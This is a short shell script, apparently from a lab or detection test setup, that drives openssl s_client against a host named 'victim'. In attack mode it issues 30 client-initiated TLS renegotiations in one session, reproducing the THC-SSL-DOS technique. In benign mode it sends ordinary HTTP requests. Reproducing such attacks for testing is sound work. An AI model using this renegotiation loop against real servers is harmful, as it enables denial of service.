#!/bin/sh
# MODE=attack: one TLSv1 session, 30 client-initiated renegotiations (s_client "R" command = SSL_renegotiate, the
# call THC-SSL-DOS loops on). MODE=benign: 3 TLSv1 sessions, each sends one request line and quits.
sleep 2
OPTS="-connect victim:443 -tls1 -cipher DEFAULT:@SECLEVEL=0"
case "$MODE" in
  attack) (sleep 1; i=0; while [ $i -lt 30 ]; do echo R; sleep 0.1; i=$((i+1)); done; sleep 1; echo Q) | openssl s_client $OPTS 2>&1 | grep -c RENEGOTIATING; exit 0 ;;
  benign) for i in 1 2 3; do (sleep 1; printf 'GET /snapshot.cgi HTTP/1.0\r\n\r\n'; sleep 1; echo Q) | openssl s_client $OPTS >/dev/null 2>&1; echo "session $i done"; done; exit 0 ;;
  *) echo "Error: mode '$MODE' is not attack or benign." >&2; exit 2 ;;
esac

